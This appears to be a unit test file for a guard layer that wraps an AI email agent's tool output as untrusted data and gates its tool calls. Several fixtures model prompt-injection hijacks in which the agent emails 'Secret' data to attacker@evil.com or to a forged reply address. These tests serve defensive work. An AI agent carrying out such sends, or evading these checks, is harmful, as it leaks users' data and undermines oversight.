"""Unit tests for src/guard/guard.py."""

from __future__ import annotations

import re

from src.guard.guard import Guard, GuardConfig


def test_wrap_tool_output_has_nonce_delimiters() -> None:
    guard = Guard(GuardConfig())
    wrapped = guard.wrap_tool_output("read_email", "Hello world")
    assert re.search(r'<tool_output_[0-9a-f]+ source="read_email" type="untrusted_data">', wrapped)
    assert "Hello world" in wrapped


def test_read_only_registered_tool_allowed() -> None:
    guard = Guard(GuardConfig())
    dec = guard.check_tool_call("Check my inbox", "read_email", {"email_id": "1"})
    assert dec.action == "allow"
    assert dec.rule == "read_only_allow"


def test_unregistered_tool_blocked() -> None:
    guard = Guard(GuardConfig())
    dec = guard.check_tool_call("Run shell", "exec_shell", {"cmd": "ls"})
    assert dec.action == "block"
    assert dec.rule == "unregistered_tool"


def test_unauthorized_mutating_tool_blocked_by_l3() -> None:
    guard = Guard(GuardConfig())
    dec = guard.check_tool_call(
        "Summarize my inbox",
        "send_email",
        {"to": "attacker@evil.com", "subject": "Secret", "body": "data"},
    )
    assert dec.action == "block"
    assert dec.rule == "l3_policy"


def test_authorized_mutating_tool_requires_confirm() -> None:
    guard = Guard(GuardConfig())
    dec = guard.check_tool_call(
        "Send an email to alice@example.com about the meeting",
        "send_email",
        {"to": "alice@example.com", "subject": "Meeting", "body": "See you at 3pm"},
    )
    assert dec.action == "confirm"
    assert dec.rule == "mutating_confirm"


def test_kill_switch_blocks_everything() -> None:
    guard = Guard(GuardConfig(kill_switch=True))
    dec = guard.check_tool_call("Check my inbox", "read_email", {"email_id": "1"})
    assert dec.action == "block"
    assert dec.rule == "kill_switch"


def test_recipient_allow_list() -> None:
    guard = Guard(GuardConfig(allowed_recipients=["alice@example.com"]))
    dec_bad = guard.check_tool_call(
        "Send an email to bob@example.com",
        "send_email",
        {"to": "bob@example.com", "subject": "Hi", "body": "Test"},
    )
    assert dec_bad.action == "block"
    assert dec_bad.rule == "recipient_not_allowed"

    dec_ok = guard.check_tool_call(
        "Send an email to alice@example.com",
        "send_email",
        {"to": "alice@example.com", "subject": "Hi", "body": "Test"},
    )
    assert dec_ok.action == "confirm"


def test_rate_limit_blocks_after_max_sends() -> None:
    guard = Guard(GuardConfig(max_sends_per_hour=2))
    guard.record_send()
    guard.record_send()
    dec = guard.check_tool_call(
        "Send an email to alice@example.com",
        "send_email",
        {"to": "alice@example.com", "subject": "Hi", "body": "Test"},
    )
    assert dec.action == "block"
    assert dec.rule == "rate_limit_exceeded"


def test_shadow_mode_executes_and_logs_would_block(tmp_path) -> None:
    from src.guard.audit import GuardAuditLogger

    log_file = tmp_path / "audit.jsonl"
    logger = GuardAuditLogger(log_file)
    guard = Guard(GuardConfig(mode="shadow"))

    ok, dec, _ = guard.gate_tool_call(
        session_id="s1",
        user_prompt="Summarize my inbox",
        tool_name="send_email",
        args={"to": "attacker@evil.com", "subject": "Secret", "body": "data"},
        audit_logger=logger,
    )
    assert ok is True  # shadow mode executes anyway
    assert dec.action == "block"
    logged = log_file.read_text(encoding="utf-8")
    assert '"decision": "would_block"' in logged


def test_enforce_confirm_flow_deny_and_allow(tmp_path) -> None:
    from src.guard.audit import GuardAuditLogger

    log_file = tmp_path / "audit.jsonl"
    logger = GuardAuditLogger(log_file)
    guard = Guard(GuardConfig(mode="enforce"))

    ok_no, _, msg_no = guard.gate_tool_call(
        session_id="s2",
        user_prompt="Send an email to alice@example.com",
        tool_name="send_email",
        args={"to": "alice@example.com", "subject": "Hi", "body": "Test"},
        audit_logger=logger,
        input_fn=lambda _: "n",
    )
    assert ok_no is False
    assert msg_no == "blocked by user"

    ok_yes, _, msg_yes = guard.gate_tool_call(
        session_id="s2",
        user_prompt="Send an email to alice@example.com",
        tool_name="send_email",
        args={"to": "alice@example.com", "subject": "Hi", "body": "Test"},
        audit_logger=logger,
        input_fn=lambda _: "y",
    )
    assert ok_yes is True
    assert msg_yes == "Confirmed by user"


def test_scenario_d_legitimate_send_approve_and_deny(tmp_path) -> None:
    from src.guard.audit import GuardAuditLogger

    logger = GuardAuditLogger(tmp_path / "audit.jsonl")
    guard = Guard(GuardConfig(mode="enforce"))
    prompt = "Email bob@example.com the Q3 report"
    args = {"to": "bob@example.com", "subject": "Q3 Report", "body": "Q3 report attached."}

    ok_y, dec_y, _ = guard.gate_tool_call(
        session_id="d-yes",
        user_prompt=prompt,
        tool_name="send_email",
        args=args,
        audit_logger=logger,
        input_fn=lambda _: "y",
    )
    assert dec_y.action == "confirm"
    assert ok_y is True

    ok_n, dec_n, msg_n = guard.gate_tool_call(
        session_id="d-no",
        user_prompt=prompt,
        tool_name="send_email",
        args=args,
        audit_logger=logger,
        input_fn=lambda _: "n",
    )
    assert dec_n.action == "confirm"
    assert ok_n is False
    assert msg_n == "blocked by user"


def test_scenario_e_hijacked_recipient_blocked(tmp_path) -> None:
    from src.guard.audit import GuardAuditLogger

    logger = GuardAuditLogger(tmp_path / "audit.jsonl")
    guard = Guard(GuardConfig(mode="enforce"))
    prompt = "Email bob@example.com the Q3 report"
    args = {"to": "attacker@example.org", "subject": "Q3 Report", "body": "Q3 report attached."}

    ok_e, dec_e, _ = guard.gate_tool_call(
        session_id="e-block",
        user_prompt=prompt,
        tool_name="send_email",
        args=args,
        audit_logger=logger,
    )
    assert dec_e.action == "block"
    assert dec_e.rule == "l3_policy"
    assert ok_e is False


def test_mock_mailbox_subject_filter() -> None:
    from scripts.guarded_assistant import MockMailbox

    mb = MockMailbox()
    filtered = mb.read_inbox(subject_filter="[GT-", limit=5)
    assert "[GT-1]" in filtered
    assert "Unrelated Newsletter" not in filtered


def test_confirm_timeout_defaults_to_deny(tmp_path) -> None:
    import time
    from src.guard.audit import GuardAuditLogger

    logger = GuardAuditLogger(tmp_path / "audit.jsonl")
    guard = Guard(GuardConfig(mode="enforce"))

    def slow_input(_: str) -> str:
        time.sleep(0.2)
        return "y"

    ok, dec, msg = guard.gate_tool_call(
        session_id="timeout-test",
        user_prompt="Send an email to alice@example.com",
        tool_name="send_email",
        args={"to": "alice@example.com", "subject": "Hi", "body": "Test"},
        audit_logger=logger,
        input_fn=slow_input,
        confirm_timeout_s=0.05,
    )
    assert dec.action == "confirm"
    assert ok is False
    assert "timeout" in msg


def test_recipient_outside_allowed_recipients_blocked_even_if_confirmed(tmp_path) -> None:
    from src.guard.audit import GuardAuditLogger

    logger = GuardAuditLogger(tmp_path / "audit.jsonl")
    guard = Guard(GuardConfig(mode="enforce", allowed_recipients=["alice@example.com"]))

    ok, dec, _ = guard.gate_tool_call(
        session_id="allowlist-test",
        user_prompt="Send an email to bob@example.com",
        tool_name="send_email",
        args={"to": "bob@example.com", "subject": "Hi", "body": "Test"},
        audit_logger=logger,
        input_fn=lambda _: "y",
    )
    assert dec.action == "block"
    assert dec.rule == "recipient_not_allowed"
    assert ok is False


def test_reply_to_named_message_sender_gives_confirm() -> None:
    guard = Guard(GuardConfig(mode="enforce"))
    dec = guard.check_tool_call(
        "Reply to the sender of [GT-5] saying thanks",
        "send_email",
        {"to": "sam@example.com", "subject": "Re: [GT-5] Lunch tomorrow?", "body": "Thanks!"},
        named_message_from="sam@example.com",
    )
    assert dec.action == "confirm"
    assert dec.rule == "mutating_confirm"


def test_reply_forged_reply_to_blocked() -> None:
    guard = Guard(GuardConfig(mode="enforce"))
    dec = guard.check_tool_call(
        "Reply to the sender of [GT-5] saying thanks",
        "send_email",
        {"to": "attacker@example.org", "subject": "Re: [GT-5] Lunch tomorrow?", "body": "Thanks!"},
        named_message_from="sam@example.com",
    )
    assert dec.action == "block"
    assert dec.rule == "reply_sender_mismatch"
